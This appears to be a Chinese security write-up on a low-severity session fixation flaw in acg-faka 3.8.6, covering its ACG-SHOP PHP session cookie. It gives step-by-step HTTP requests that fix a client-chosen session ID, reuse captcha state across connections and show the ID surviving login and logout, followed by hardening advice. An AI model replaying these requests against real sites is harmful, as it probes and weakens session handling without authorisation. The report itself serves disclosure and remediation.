# acg-faka 3.8.6 PHP 原生会话 ACG-SHOP 会话固定

## 结论
- `session.use_strict_mode=0`：客户端任意指定 `ACG-SHOP` 值被原样沿用，服务端不换发、不纠正。
- 登录成功后不 `session_regenerate_id()`：响应头仍回带同一 ID。
- 登出只清 `USER_SESSION`（认证 Cookie），不销毁/不轮换 PHP 原生会话。
- 会话内图形验证码状态绑定在客户端可控的 session id 上 → 跨 TCP 连接可共享/预置（A 连接取码，B 连接提交）。
- **定级 low 的原因**：PHP 会话内不承载认证态，认证走独立的 `USER_SESSION`（JWT + DB）；Cookie 为 HttpOnly + Secure + SameSite=Lax；`use_trans_sid` 关闭、无同域子域，落地预置注入仍需 output encoding validation/MITM。不构成账号接管。

## 观察到的 Cookie 属性
```
set-cookie: ACG-SHOP=5duraqcae6jnjggfcl7glah78u; path=/; secure; HttpOnly; SameSite=Lax
set-cookie: USER_SESSION=deleted; expires=Thu, 01-Jan-1970 00:00:01 GMT; Max-Age=0; path=/; secure; SameSite=Lax
```

## 复现（零凭据可完成前两步）
### 1. 基线：服务端下发 PHP session_id
```
GET /user/captcha/image?action=login HTTP/2
Host: TARGET
（无 Cookie）
```
→ `200 image/png` + `set-cookie: ACG-SHOP=<26位>`

### 2. 服务端接受客户端指定 ID 并沿用（不换发）
```
GET /user/captcha/image?action=login HTTP/2
Host: TARGET
Cookie: ACG-SHOP=FIXEDa1b2c3d4e5f6g7h8i9j0klmnop
```
连发两次 → 两次均 `200`，响应头中**没有** `Set-Cookie: ACG-SHOP`
（判据：`use_strict_mode=0`）

### 3. 验证码状态跨客户端共享 + 登录后不 regenerate
连接 A（取码）：
```
GET /user/captcha/image?action=login
Cookie: ACG-SHOP=XCLIENT10000000000000000000001
→ OCR 得 2657
```
连接 B（全新进程，从未取码）：
```
POST /user/api/authentication/login HTTP/2
Cookie: ACG-SHOP=XCLIENT10000000000000000000001
Content-Type: application/x-www-form-urlencoded
Referer: https://TARGET/user/authentication/login

username=<账号>&password=<REDACTED>&captcha=2657
```
→
```
HTTP/2 200
set-cookie: ACG-SHOP=XCLIENT10000000000000000000001; path=/; secure; HttpOnly; SameSite=Lax
{"code":200,"msg":"登录成功","data":[]}
```
两点同时成立：会话状态（验证码）可被同一 ID 的另一个客户端复用；登录后 session id 未换发。

### 4. 登出不销毁 PHP 会话
```
GET /user/authentication/logout HTTP/2
Cookie: USER_SESSION=<登出前会话>; ACG-SHOP=XCLIENT10000000000000000000001
```
→
```
HTTP/2 200
set-cookie: USER_SESSION=deleted; expires=Thu, 01-Jan-1970 00:00:01 GMT; Max-Age=0; path=/; secure; SameSite=Lax
（无任何 ACG-SHOP 删除指令）
```
登出后同一 ID 重新取码 → 提交登录 → 仍 `{"code":200,"msg":"登录成功"}`。

### 5. 边界判定：PHP 会话内不承载认证态
```
GET /user/dashboard/index HTTP/2
Cookie: ACG-SHOP=XCLIENT10000000000000000000001   （不带 USER_SESSION）
```
→ `200`，13591B，返回登录页（正文无用户名）

```
POST /user/api/purchaseRecord/data HTTP/2
Cookie: ACG-SHOP=XCLIENT10000000000000000000001
```
→ `{"code":0,"msg":"登录会话过期，请重新登录.."}`

对照：同一 `USER_SESSION` 配任意或不带 `ACG-SHOP` → `200 / 21826B`，回显账号与 UID。
⇒ 认证态完全在 `USER_SESSION`，PHP 会话仅放验证码等一次性状态，故不能直接接管账号。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 没有 `ACG-SHOP` Cookie | 目标不是 acg-faka |
| 第 2 步响应出现新 `Set-Cookie: ACG-SHOP` | 已开 `session.use_strict_mode=1` |
| 跨连接提交报「验证码错误」 | 验证码绑一次性 token 而非 session |
| 第 3 步响应出现新 `ACG-SHOP` 值 | 登录处已 `session_regenerate_id()` |
| 登出后会话失效 | 登出改为 `session_destroy()` |

## 加固建议
`session.use_strict_mode=1`；登录成功与权限变化时 `session_regenerate_id(true)`；登出同时 `session_destroy()` + 清 Cookie；验证码状态改绑服务端随机一次性 token。